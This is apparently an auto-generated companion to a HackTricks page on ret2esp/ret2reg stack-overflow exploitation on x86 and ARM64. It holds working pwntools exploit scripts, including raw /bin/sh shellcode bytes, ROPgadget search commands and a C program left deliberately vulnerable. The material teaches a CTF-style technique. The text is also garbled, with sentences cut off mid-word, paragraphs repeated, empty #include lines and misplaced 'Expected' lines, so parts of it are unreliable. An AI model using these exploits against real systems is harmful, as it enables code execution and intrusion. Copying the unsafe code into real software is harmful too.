# Ret2esp / Ret2reg

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DD18B5E0C6AC0D4B`
> Repository: shishirsub10/hacktricks
> Original path: binary-exploitation/rop-return-oriented-programing/ret2esp-ret2reg.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/rop-return-oriented-programing/ret2esp-ret2reg.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Unknown
**Difficulty:** 

## Description

Because the ESP (Stack Pointer) always points to the top of the stack, this technique involves replacing the EIP (Instruction Pointer) with the address of a jmp esp or call esp instruction. By doing this, the shellcode is placed right after the overwritten EIP. When the ret instruction executes, ESP points to the next address, precisely where the shellcode is stored. If Address Space Layout Randomization (ASLR) is not enabled in Windows or Linux, it's possible to use jmp esp or call esp instructions found in shared libraries. However, with ASLR active, one might need to look within the vulnerable program itself for these instructions (and you might need to defeat PIE). Moreover, being able t

## Concept

Because the ESP (Stack Pointer) always points to the top of the stack, this technique involves replacing the EIP (Instruction Pointer) with the address of a jmp esp or call esp instruction. By doing this, the shellcode is placed right after the overwritten EIP. When the ret instruction executes, ESP points to the next address, precisely where the shellcode is stored. If Address Space Layout Randomization (ASLR) is not enabled in Windows or Linux, it's possible to use jmp esp or call esp instructions found in shared libraries. However, with ASLR active, one might need to look within the vulnerable program itself for these instructions (and you might need to defeat PIE). Moreover, being able t

## Objective

Reproduce the documented solution for Ret2esp / Ret2reg and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Lacking space
- Example
- Example (command 2)
- Ret2sp

## Tools

python, pwntools, gdb

## Phases

### analysis: Lacking space

If you are lacking space to write after overwriting RIP (maybe just a few bytes), write an initial jmp shellcode like: And write the shellcode early in the stack.

Documented artifact:
sub rsp, 0x30
jmp rsp

### analysis: Example

You can find an example of this technique in https://ir0nstone.gitbook.io/notes/types/stack/reliable-shellcode/using-rsp with a final exploit like: You can see another example of this technique in https://guyinatuxedo.github.io/17-stack\_pivot/xctf16\_b0verflow/index.html. There is a buffer overflow without NX enabled, it's used a gadget to reduce the address of $esp and then a jmp esp; to jump to the shellcode:

```python
from pwn import *

elf = context.binary = ELF('./vuln')
p = process()

jmp_rsp = next(elf.search(asm('jmp rsp')))

payload = b'A' * 120
payload += p64(jmp_rsp)
payload += asm('''
    sub rsp, 10;
    jmp rsp;
''')

pause()
p.sendlineafter('RSP!\n', payload)
p.interactive()
```

### analysis: Example (command 2)

You can find an example of this technique in https://ir0nstone.gitbook.io/notes/types/stack/reliable-shellcode/using-rsp with a final exploit like: You can see another example of this technique in https://guyinatuxedo.github.io/17-stack\_pivot/xctf16\_b0verflow/index.html. There is a buffer overflow without NX enabled, it's used a gadget to reduce the address of $esp and then a jmp esp; to jump to the shellcode:

```python
# From https://guyinatuxedo.github.io/17-stack_pivot/xctf16_b0verflow/index.html
from pwn import *

# Establish the target process
target = process('./b0verflow')
#gdb.attach(target, gdbscript = 'b *0x080485a0')

# The shellcode we will use
# I did not write this, it is from: http://shell-storm.org/shellcode/files/shellcode-827.php
shellcode = "\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x50\x53\x89\xe1\xb0\x0b\xcd\x80"

# Establish our rop gadgets

# 0x08048504 : jmp esp
jmpEsp = p32(0x08048504)

# 0x080484fd : push ebp ; mov ebp, esp ; sub esp, 0x24 ; ret
pivot = p32(0x80484fd)

# Make the payload

payload = ""
payload += jmpEsp # Our jmp esp gadget
payload += shellcode # Our shellcode
payload += "1"*(0x20 - len(shellcode)) # Filler between end of shellcode and saved return address
payload += pivot # Our pivot gadget

# Send our payload
target.sendline(payload)

# Drop to an interactive shell
target.interactive()
```

### analysis: Ret2sp

In ARM64 there aren't instructions allowing to jump to the SP registry. It might be possible to find a gadget that moves sp to a registry and then jumps to that registry, but in the libc of my kali I couldn't find any gadget like that: {% code overflow="wrap" %} The only ones I discovered would change the value of the registry where sp was copied before jumping to it (so it would become useless):

```bash
for i in `seq 1 30`; do
    ROPgadget --binary /usr/lib/aarch64-linux-gnu/libc.so.6 | grep -Ei "[mov|add] x${i}, sp.* ; b[a-z]* x${i}( |$)";
done
```

### analysis: Ret2reg

If a registry has an interesting address it's possible to jump to it just finding the adequate instruction. You could use something like: {% code overflow="wrap" %} In ARM64, it's x0 who stores the return value of a function, so it could be that x0 stores the address of a buffer controlled by the user with a shellcode to execute. Example code: Checking the disassembly of the function it's possible to see that the address to the buffer (vulnerable to bof and controlled by the user) is stored in x

```bash
ROPgadget --binary /usr/lib/aarch64-linux-gnu/libc.so.6 | grep -Ei " b[a-z]* x[0-9][0-9]?";
```

**Expected:** return value of a function, so it could be that x0 stores the address of a buffer controlled by the user with a shellcode to execute.

### analysis: Ret2reg (command 2)

If a registry has an interesting address it's possible to jump to it just finding the adequate instruction. You could use something like: {% code overflow="wrap" %} In ARM64, it's x0 who stores the return value of a function, so it could be that x0 stores the address of a buffer controlled by the user with a shellcode to execute. Example code: Checking the disassembly of the function it's possible to see that the address to the buffer (vulnerable to bof and controlled by the user) is stored in x

```c
// clang -o ret2x0 ret2x0.c -no-pie -fno-stack-protector -Wno-format-security -z execstack

#include 
#include 

void do_stuff(int do_arg){
    if (do_arg == 1)
        __asm__("br x0");
    return;
}

char* vulnerable_function() {
    char buffer[64];
    fgets(buffer, sizeof(buffer)*3, stdin);
    return buffer;
}

int main(int argc, char **argv) {
    char* b = vulnerable_function();
    do_stuff(2)
    return 0;
}
```

**Expected:** return value of a function, so it could be that x0 stores the address of a buffer controlled by the user with a shellcode to execute.

### analysis: Ret2reg (command 3)

If a registry has an interesting address it's possible to jump to it just finding the adequate instruction. You could use something like: {% code overflow="wrap" %} In ARM64, it's x0 who stores the return value of a function, so it could be that x0 stores the address of a buffer controlled by the user with a shellcode to execute. Example code: Checking the disassembly of the function it's possible to see that the address to the buffer (vulnerable to bof and controlled by the user) is stored in x

```python
from pwn import *

p = process('./ret2x0')
elf = context.binary = ELF('./ret2x0')

stack_offset = 72
shellcode = asm(shellcraft.sh())
br_x0 = p64(0x4006a0) # Addr of: br x0;
payload = shellcode + b"A" * (stack_offset - len(shellcode)) + br_x0

p.sendline(payload)
p.interactive()
```

**Expected:** return value of a function, so it could be that x0 stores the address of a buffer controlled by the user with a shellcode to execute.

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `binary-exploitation/rop-return-oriented-programing/ret2esp-ret2reg.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/rop-return-oriented-programing/ret2esp-ret2reg.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
